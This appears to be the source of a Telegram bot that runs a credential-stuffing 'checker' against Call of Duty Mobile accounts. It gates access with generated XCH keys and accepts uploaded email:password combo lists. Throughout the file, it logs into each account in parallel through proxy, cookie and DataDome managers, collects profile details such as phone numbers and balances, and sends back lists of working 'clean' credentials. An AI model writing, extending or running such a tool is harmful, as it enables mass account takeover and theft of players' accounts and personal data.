import json, time, uuid, threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from telegram import Update
from telegram.ext import ContextTypes
from telegram.constants import ParseMode
from config import *
from checker_core import (
    _make_session, clean_account_line, format_codm_region, format_mobile_number,
    prelogin, login, get_codm_access_token, DataDomeManager, CookieManager, ProxyManager,
    get_user_profile, get_codm_account_info
)

class KeyStore:
    def __init__(self):
        self.lock = threading.Lock()
        self.keys = _load(ACCESS_KEY_FILE, {})
        self.used = _load(USED_KEY_FILE, {})
    def _save(self):
        _save(ACCESS_KEY_FILE, self.keys); _save(USED_KEY_FILE, self.used)
    def generate(self, max_acc=MAX_ACCOUNTS_PER_KEY, ttl=KEY_TTL_SECONDS, by=0):
        k = f"XCH-{uuid.uuid4().hex[:16].upper()}"
        with self.lock:
            self.keys[k] = {"max_accounts": max_acc, "ttl": ttl, "used": False, "used_by": None, "created_by": by}
            self._save()
        return k
    def redeem(self, key, uid):
        key = key.strip().upper()
        with self.lock:
            if key in self.used:
                inf = self.used[key]
                if inf["user_id"] == uid:
                    if time.time() > inf["expires_at"]: return False, "❌ Key expired."
                    return True, f"✅ Active key. Valid ~{int((inf['expires_at']-time.time())//3600)}h."
                return False, "❌ Key used by another user."
            if key not in self.keys: return False, "❌ Invalid key."
            inf = self.keys[key]
            self.used[key] = {"user_id": uid, "expires_at": time.time() + inf["ttl"], "max_accounts": inf["max_accounts"], "accounts_checked": 0}
            inf["used"] = True; inf["used_by"] = uid; self._save()
        return True, f"✅ Key activated! Valid {inf['ttl']//3600}h, max {inf['max_accounts']} accounts."
    def validate(self, uid):
        with self.lock:
            for k, inf in self.used.items():
                if inf["user_id"] == uid:
                    if time.time() > inf["expires_at"]: return False, None, "❌ Key expired."
                    return True, inf, ""
            return False, None, "❌ No active checker key. Use /redeem XCH-KEY"
    def get_key_info(self, uid):
        for k, inf in self.used.items():
            if inf["user_id"] == uid: return {"key": k, **inf}
        return None
    def increment_usage(self, uid, cnt):
        for k, inf in self.used.items():
            if inf["user_id"] == uid: inf["accounts_checked"] += cnt; self._save(); return True
        return False
    def revoke(self, key):
        key = key.strip().upper()
        with self.lock: self.used.pop(key, None); self.keys.pop(key, None); self._save()
        return True

keystore = KeyStore()

class UserState:
    def __init__(self):
        self.accounts = []; self.running = False; self.cancel_event = threading.Event()
        self.stats = {k: 0 for k in ("total","done","valid","invalid","clean","not_clean","has_codm","no_codm","error")}
        self.clean_lines = []; self.results_file = None; self.chat_id = None; self.msg_id = None

user_states = {}
state_lock = threading.Lock()

def get_checker_state(uid):
    with state_lock:
        if uid not in user_states: user_states[uid] = UserState()
        return user_states[uid]

def check_account_worker(acc, pwd, dm, cm, pm):
    res = {"account": acc, "password": pwd, "is_error": True, "error_reason": "Unknown", "is_clean": False, "has_codm": False, "codm_level": 0, "shell_balance": 0, "uid": "N/A", "username": "N/A", "codm_region": "N/A", "codm_nickname": "N/A", "country": "N/A", "formatted_mobile": "N/A", "nickname": "N/A"}
    sess = _make_session()
    try:
        v1, v2, _ = prelogin(sess, acc, dm, cm, pm)
        if v1 in ("NO_ACCOUNT","ERROR_AUTH","IP_BLOCKED","NETWORK_ERROR"): res["error_reason"] = v1; return res
        sso = login(sess, acc, pwd, v1, v2)
        if not sso: res["error_reason"] = "Invalid credentials"; return res
        res["is_error"] = False
        prof = get_user_profile(sess)
        if prof:
            res["uid"] = str(prof.get("uid", "N/A")); res["username"] = str(prof.get("username", "N/A"))
            res["shell_balance"] = int(prof.get("shell_balance", 0) or 0); res["country"] = str(prof.get("country", "N/A"))
            res["formatted_mobile"] = format_mobile_number(prof.get("mobile_no"), prof.get("country_code"))
            res["nickname"] = str(prof.get("nickname", "N/A"))
        at, oid, cuid = get_codm_access_token(sess, acc, pwd)
        if at:
            info = get_codm_account_info(at, oid, cuid)
            if info:
                res["has_codm"] = True; res["codm_level"] = int(info.get("level", 0) or 0)
                res["codm_region"] = info.get("region", "N/A"); res["codm_nickname"] = info.get("nickname", "N/A")
        res["is_clean"] = res["has_codm"] and res["codm_level"] > 0
        return res
    except Exception as e:
        res["error_reason"] = str(e); return res
    finally: sess.close()

def _run_batch(uid, bot):
    st = get_checker_state(uid)
    dm, cm, pm = DataDomeManager(), CookieManager(), ProxyManager()
    try:
        with ThreadPoolExecutor(max_workers=MAX_THREADS) as ex:
            futs = {ex.submit(check_account_worker, a, p, dm, cm, pm): a for a, p in st.accounts}
            for fut in as_completed(futs):
                if st.cancel_event.is_set(): break
                res = fut.result()
                st.stats["done"] += 1
                if res["is_error"]: st.stats["error"] += 1; st.stats["invalid"] += 1
                else:
                    st.stats["valid"] += 1
                    if res["is_clean"]: st.stats["clean"] += 1; st.clean_lines.append(f"{res['account']}:{res['password']}")
                    else: st.stats["not_clean"] += 1
                    if res["has_codm"]: st.stats["has_codm"] += 1
                    else: st.stats["no_codm"] += 1
                with open(st.results_file, "a", encoding="utf-8") as f:
                    f.write(f"Account: {res['account']}:{res['password']} | Error: {res['error_reason']} | Clean: {res['is_clean']} | CODM Lv: {res['codm_level']}\n")
    finally:
        st.running = False
        try:
            import asyncio
            from telegram import InputFile
            async def _send():
                if st.results_file and st.results_file.exists():
                    with open(st.results_file, "rb") as f:
                        await bot.send_document(chat_id=st.chat_id, document=InputFile(f, filename=st.results_file.name), caption="📄 Checker Results")
                if st.clean_lines:
                    cf = st.results_file.with_name(st.results_file.stem + "_clean.txt")
                    cf.write_text("\n".join(st.clean_lines))
                    with open(cf, "rb") as f:
                        await bot.send_document(chat_id=st.chat_id, document=InputFile(f, filename=cf.name), caption=f"✦ Clean ({len(st.clean_lines)})")
            asyncio.run_coroutine_threadsafe(_send(), bot.loop)
        except Exception: pass

async def cmd_genkey(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS: return
    k = keystore.generate()
    await update.message.reply_text(f"🔑 <b>New Checker Key</b>\n\n<code>{k}</code>", parse_mode=ParseMode.HTML)

async def cmd_mykey(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    info = keystore.get_key_info(update.effective_user.id)
    if not info: await update.message.reply_text("❌ No active checker key."); return
    await update.message.reply_text(f"🔑 Key: <code>{info['key']}</code>\n📊 Usage: {info['accounts_checked']}/{info['max_accounts']}", parse_mode=ParseMode.HTML)

async def cmd_revoke(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS or not ctx.args: return
    keystore.revoke(ctx.args[0]); await update.message.reply_text("✅ Revoked.")

async def cmd_keys(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS: return
    lines = [f"<code>{k}</code> — {'USED' if v['used'] else 'FREE'}" for k, v in keystore.keys.items()]
    await update.message.reply_text("\n".join(lines) or "No keys.", parse_mode=ParseMode.HTML)

async def handle_checker_document(update: Update, ctx: ContextTypes.DEFAULT_TYPE, doc):
    uid = update.effective_user.id; st = get_checker_state(uid)
    ok, info, msg = keystore.validate(uid)
    if not ok: send_msg(uid, msg); return
    if st.running: send_msg(uid, "⚠️ Checker running. /cancel_checker first."); return
    if (doc.file_size or 0) > MAX_FILE_SIZE_MB * 1024 * 1024: send_msg(uid, "❌ Max 5MB."); return
    tg_file = await ctx.bot.get_file(doc.file_id)
    raw = await tg_file.download_as_bytearray()
    accounts = []; seen = set()
    for line in bytes(raw).decode("utf-8", "ignore").splitlines():
        a, p = clean_account_line(line)
        if a and p and (a, p) not in seen: accounts.append((a, p)); seen.add((a, p))
    if not accounts: send_msg(uid, "⚠️ No valid email:pass lines."); return
    st.accounts = accounts; st.running = True; st.cancel_event.clear(); st.chat_id = uid
    st.stats = {k: 0 for k in st.stats}; st.stats["total"] = len(accounts)
    st.results_file = RESULTS_DIR / f"res_{uid}_{int(time.time())}.txt"; st.results_file.write_text("")
    keystore.increment_usage(uid, len(accounts))
    send_msg(uid, f"⏳ Checking <b>{len(accounts)}</b> accounts...")
    import asyncio; asyncio.get_event_loop().run_in_executor(None, _run_batch, uid, ctx.bot)